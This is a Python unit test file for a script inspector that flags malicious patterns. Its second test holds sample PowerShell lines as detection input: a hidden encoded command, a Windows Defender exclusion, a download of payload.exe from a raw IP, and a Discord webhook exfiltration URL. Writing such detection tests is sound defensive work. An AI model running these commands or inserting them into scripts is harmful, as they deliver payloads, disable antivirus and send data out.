import unittest

from sketchcheck.script_inspector import inspect_script


class TestScriptInspector(unittest.TestCase):
    def test_clean_python_script(self):
        data = b'print("Hello, world!")\nx = 2 + 2\n'
        res = inspect_script(data, ".py")
        self.assertTrue(res["is_script"])
        self.assertEqual(res["findings"], [])

    def test_malicious_powershell_patterns(self):
        data = (
            b"powershell -w hidden -EncodedCommand SQBFAFgA\n"
            b"Add-MpPreference -ExclusionPath C:\\Temp\n"
            b"Invoke-WebRequest http://198.51.100.42/payload.exe\n"
            b"https://discord.com/api/webhooks/123/abc\n"
        )
        res = inspect_script(data, ".ps1")
        ids = {f["id"] for f in res["findings"]}
        self.assertIn("encoded_command", ids)
        self.assertIn("defender_tamper", ids)
        self.assertIn("hidden_window", ids)
        self.assertIn("raw_ip_url", ids)
        self.assertIn("webhook_exfil", ids)


if __name__ == "__main__":
    unittest.main()
